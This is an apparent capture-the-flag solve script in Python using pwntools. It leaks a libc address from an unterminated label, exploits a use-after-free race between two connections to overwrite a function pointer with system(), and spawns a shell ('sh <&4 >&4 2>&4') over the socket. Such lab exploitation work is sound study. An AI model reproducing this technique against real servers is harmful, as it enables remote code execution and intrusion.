#!/usr/bin/env python3
# Run from writeup/:
#   python3 solve.py           -> starts ../src/chall locally and connects to it
#   python3 solve.py REMOTE    -> HOST:PORT below
from pwn import *

HOST = "localhost"  # instance: host from the instance panel
PORT = 1337         # instance: 443
SSL = False         # instance: True

elf = ELF("../src/chall", checksec=False)

if args.REMOTE:
    libc = ELF("../challenge/libc.so.6", checksec=False)
else:
    libc = elf.libc  # the local process uses the system libc
    server = process(["./chall", str(PORT)], cwd="../src")
    server.recvline_contains(b"listening")


def connect():
    io = remote(HOST, PORT, ssl=SSL)
    io.recvuntil(b"> ")
    return io


c1 = connect()  # fd 4 on the server (3 is the listening socket)
c2 = connect()  # fd 5

# 1) libc leak: a 0x20-byte label has no NUL, so Status also prints f->log_func (= puts)
c1.sendline(b"1")
c1.sendlineafter(b"): ", b"0")
c1.sendafter(b"label: ", b"A" * 0x20)
c1.sendlineafter(b"> ", b"2")
c1.recvuntil(b"[0] " + b"A" * 0x20)
raw = c1.recvline(drop=True)
# ~1% of server starts: a 0x00 byte inside the address cuts the %s leak; restart the instance
assert len(raw) == 6, f"leak cut by a NUL byte ({raw.hex()}), restart the instance and retry"
leak = u64(raw.ljust(8, b"\0"))
libc.address = leak - libc.sym.puts
print(f"puts = {leak:#x}, libc base = {libc.address:#x}")

# 2) c1 takes the filter pointer and sleeps for 5 seconds while "cleaning"
c1.sendlineafter(b"> ", b"3")
c1.sendlineafter(b"): ", b"0")
c1.recvuntil(b"Pulling out leaves")

# 3) c2 frees the filter; the log message (malloc(0x28), never freed) gets the same chunk
cmd = b"sh <&4 >&4 2>&4"
c2.sendline(b"4")
c2.sendlineafter(b"): ", b"0")
c2.sendlineafter(b"> ", b"5")
c2.sendafter(b"chars): ", cmd.ljust(0x20, b"\0") + p64(libc.sym.system))
c2.recvuntil(b"logged.")

# 4) when the sleep ends, f->log_func(f->label) is system("sh <&4 >&4 2>&4"): a shell on c1
c1.interactive()
